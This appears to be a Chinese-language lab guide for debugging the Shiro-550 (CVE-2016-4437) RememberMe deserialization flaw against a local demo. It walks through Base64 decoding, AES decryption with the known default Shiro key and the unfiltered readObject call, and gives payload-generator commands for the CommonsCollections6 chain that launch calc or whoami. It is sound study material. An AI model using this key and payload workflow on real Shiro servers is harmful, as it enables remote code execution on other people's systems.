# Shiro-550 反序列化调试指南

> 🔍 一步步追踪漏洞触发流程，从 Cookie 到 RCE

## 📋 概述

`DebugTest.java` 是一个专门用于**追踪 CVE-2016-4437 反序列化流程**的调试工具。它完整模拟了 Shiro 处理 RememberMe Cookie 的过程，并提供了详细的断点位置。

---

## 🎯 调试目标

追踪这个完整调用链：

```
Cookie(rememberMe) 
    ↓ Base64解码
原始字节(IV+密文)
    ↓ 分离
IV(16字节) + 密文
    ↓ AES-128-CBC解密
Java序列化数据
    ↓ ObjectInputStream.readObject()
恶意对象实例化
    ↓ 命令执行
计算器弹出！
```

---

## 🚀 快速开始

### 1️⃣ 生成测试 Payload

```bash
cd F:\Tools\codexwork\shiro

# 生成 CC6 payload
python gen_payload.py CC6 calc

# 查看生成的 Cookie
type payload_CommonsCollections6_calc.txt
```

### 2️⃣ IDEA 中运行调试

```
文件位置: src/test/java/com/example/shirodemo/DebugTest.java
```

**运行方式：**
1. 打开 `DebugTest.java`
2. 在关键行打断点（见下表）
3. 右键 → **Debug 'DebugTest.main()'**

---

## 🔴 关键断点位置

| 行号 | 代码位置 | 说明 | 查看变量 |
|------|---------|------|---------|
| **46** | `base64Decoded = Base64.decode(cookie)` | Base64解码后 | `base64Decoded` (1752字节) |
| **55** | `breakpointSplitIV(...)` | 分离IV和密文 | `iv`, `encrypted` |
| **67** | `decryptedBytes = cipher.doFinal(...)` | AES解密后 | `decryptedBytes` (1281字节) |
| **85** | `Object obj = doDeserialize(...)` | ⭐ **漏洞触发点** | `obj` (反序列化对象) |

### 在 IDEA 中设置断点

```
1. 打开 DebugTest.java
2. 点击行号左侧空白处 (Ctrl+F8)
3. 出现红色圆点 = 断点设置成功
```

---

## 📊 调试流程详解

### Step 1: 输入 Cookie
```java
String cookieValue = "rememberMe=xxxxx...";
// 显示: 1752 字符的 Base64
```

**控制台输出：**
```
[STEP 1] 原始 Cookie:
  Base64: ZH9QmIStlZBUwZbNqRv7Anf75tnUHMXm8sMZIScCn...
  长度: 1752 字符
```

---

### Step 2: Base64 解码
```java
// Shiro: org.apache.shiro.codec.Base64.decode(byte[])
byte[] base64Decoded = Base64.decode(cookieValue);
```

**关键检查点：**
- 解码后长度：**1752 字节 → 1312 字节**左右
- 前16字节：**随机 IV**
- 第16字节后：**AES 加密数据**

**控制台输出：**
```
[STEP 2] Base64 解码:
  解码后: 1312 字节
  前16字节(IV): E1 8C 45 20 AD 95 90 54 C1 96 CD A9 1B FB ...
```

**断点位置：** 第 46 行

---

### Step 3: 分离 IV 和密文
```java
// 手动分离
byte[] iv = new byte[16];
byte[] encrypted = new byte[base64Decoded.length - 16];
System.arraycopy(base64Decoded, 0, iv, 0, 16);
System.arraycopy(base64Decoded, 16, encrypted, 0, base64Decoded.length - 16);
```

**关键检查点：**
- **IV**: 16 字节 (随机生成，每次不同)
- **密文**: 剩余字节

**控制台输出：**
```
[STEP 3] 分离 IV 和 密文:
  IV (16字节): E1 8C 45 20 AD 95 90 54 C1 96 CD A9 1B FB ...
  密文 (1296 字节): AC ED 00 05 73 72 00 11 ...
```

**断点位置：** 第 55 行

---

### Step 4: AES-128-CBC 解密
```java
// Shiro 密钥: kPH+bIxk5D2deZiIxcaaaA==
byte[] key = Base64.decode("kPH+bIxk5D2deZiIxcaaaA==");

Cipher cipher = Cipher.getInstance("AES/CBC/PKCS5Padding");
cipher.init(Cipher.DECRYPT_MODE, 
    new SecretKeySpec(key, "AES"), 
    new IvParameterSpec(iv));
    
byte[] decryptedBytes = cipher.doFinal(encrypted);
```

**关键检查点：**
- **密钥长度**: 16 字节 (AES-128)
- **解密前**: 1296 字节
- **解密后**: ~1281 字节 (PKCS5Padding 自动去填充)
- **前4字节**: `AC ED 00 05` (Java序列化魔数)

**控制台输出：**
```
[STEP 4] AES-128-CBC 解密:
  密钥: kPH+bIxk5D2deZiIxcaaaA==
  密钥长度: 16 字节 (AES-128)
  解密后: 1281 字节
  前4字节: AC ED 00 05
  ✓ 是有效的 Java 序列化数据 (Magic: 0xAC ED)
```

**断点位置：** 第 67 行

**失败情况：**
```
✗ 不是 Java 序列化数据！可能是:
  - 密钥错误
  - Padding 错误
  - 数据损坏
```

---

### Step 5: 反序列化 (⭐ 漏洞触发点！)
```java
// ⭐ 关键漏洞点：没有过滤，直接反序列化！
ByteArrayInputStream bais = new ByteArrayInputStream(decryptedBytes);
ObjectInputStream ois = new ObjectInputStream(bais);
Object obj = ois.readObject();  // ← 就在这里触发 RCE！
```

**关键检查点：**
- 如果 **CC6 payload**: 会触发 `TiedMapEntry.hashCode()` → `LazyMap.get()` → `InvokerTransformer.transform()` → `Runtime.exec()`
- 如果 **正常登录**: 返回 `SimplePrincipalCollection`

**控制台输出（恶意payload）：**
```
[STEP 5] 反序列化 (漏洞触发点！):
  使用: ObjectInputStream.readObject()
  ⚠️ 没有过滤，直接反序列化！
```

**断点位置：** 第 85 行 ⭐⭐⭐

**此时注意：** 如果 debugger 继续执行，会看到 `calc.exe` 神奇地弹出！

---

### Step 6: 分析结果
```java
if (obj instanceof PrincipalCollection) {
    // 正常登录
    System.out.println("✓ 这是正常的 PrincipalCollection");
} else {
    // 恶意 payload
    System.out.println("⚠️ 这是: " + obj.getClass().getName());
}
```

**恶意 payload 的输出：**
```
[STEP 6] 反序列化完成:
  对象类型: java.util.HashMap$EntrySet
  ⚠️ 这是: java.util.HashMap$EntrySet
  ⚠️ 可能是恶意 payload！
```

**说明：** 
- CC6 链使用 `TiedMapEntry` 触发 `LazyMap`
- 最终对象可能是 `HashMap$EntrySet` 等集合类型
- 在构造过程中已经触发了命令执行！

---

## 🐛 常见问题调试

### 问题 1: 解密失败 (deleteMe)

**现象：**
```
[ERROR] 异常: javax.crypto.BadPaddingException
消息: Given final block not properly padded
```

**原因：**
- 密钥不匹配
- Base64 编码错误
- 数据损坏

**排查：**
```
1. 确认 ShiroConfig.java 的密钥是 kPH+bIxk5D2deZiIxcaaaA==
2. 确认 import org.apache.shiro.codec.Base64;
3. 重新编译: mvn clean package -DskipTests
```

---

### 问题 2: 不是 Java 序列化数据

**现象：**
```
✗ 不是 Java 序列化数据！
```

**检查点：**
- Step 4 断点查看 `decryptedBytes` 前4字节
- 应该是 `AC ED 00 05`
- 如果不是，说明 AES 解密失败

---

### 问题 3: 反序列化不弹出计算器

**原因：**
- JDK 版本太高，CC1/CC3 被修复
- 类不在 classpath 中

**解决：**
```bash
# 改用 CC6 链
python gen_payload.py CC6 calc
```

---

## 📚 进阶调试

### 查看序列化数据结构

在 **Step 4** 断点处，在 IDEA 的 `Variables` 窗口查看：

```
decryptedBytes = byte[1281]
  [0] = -84  (0xAC)
  [1] = -83  (0xED) ← Java序列化魔数
  [2] = 0    (版本高位)
  [3] = 5    (版本低位)
  [4] = 115  (0x73 = TC_OBJECT)
  ...
```

### 查看对象类型

在 **Step 5** (`readObject()` 后) 断点：

```
obj = {Object@1234}
  → 点击展开看具体类型
  → 如果是恶意 payload，会看到 HashMap、TiedMapEntry 等
```

### 追踪调用栈

在 **Step 5** 断点，查看底部 `Frames` 窗口：

```
Stack Frame:
  at DebugTest.doDeserialize()
  at DebugTest.traceShiroDeserialization()
  at DebugTest.main()
```

---

## 🔧 修改测试

### 修改 Cookie 值

打开 `DebugTest.java`，修改 `main` 方法：

```java
public static void main(String[] args) {
    // 方式1：从文件自动读取（推荐）
    String sampleCookie = readCookieFromFile();
    
    // 方式2：手动输入
    // String sampleCookie = "your_cookie_here";
    
    traceShiroDeserialization(sampleCookie);
}
```

### 测试不同的 Payload

```bash
# 测试 CC6
python gen_payload.py CC6 calc

# 测试 CC1 (可能失败)
python gen_payload.py CC1 calc

# 测试 whoami
python gen_payload.py CC6 whoami
```

每次生成后，Debug 运行 `DebugTest` 查看差异。

---

## 🎯 调试学习建议

1. **第一次运行**：不设断点，看完整输出
2. **第二次运行**：在第 46 行打断点，看 Base64 解码
3. **第三次运行**：在第 67 行打断点，看 AES 解密
4. **第四次运行**：在第 85 行打断点 ⭐，单步进入 `readObject()`
5. **对比测试**：对比正常登录 Cookie 和恶意 payload 的区别

---

## 📋 快捷键速查

| 操作 | Windows | Mac |
|------|---------|-----|
| 设置/取消断点 | `Ctrl+F8` | `Cmd+F8` |
| Debug 运行 | `Shift+F9` | `Ctrl+D` |
| Step Into (进入方法) | `F7` | `F7` |
| Step Over (跳过) | `F8` | `F8` |
| Resume (继续) | `F9` | `F9` |
| Evaluate Expression | `Alt+F8` | `Opt+F8` |

---

## ✅ 调试检查清单

- [ ] 已生成 `payload_CommonsCollections6_calc.txt`
- [ ] 已打开 `DebugTest.java`
- [ ] 已在关键行设置断点
- [ ] 已 Debug 运行并停在断点
- [ ] 已查看变量值变化
- [ ] 已追踪到 `readObject()` 调用
- [ ] 已看到 `calc.exe` 弹出（说明成功）

---

**Happy Debugging!** 🐛🔍
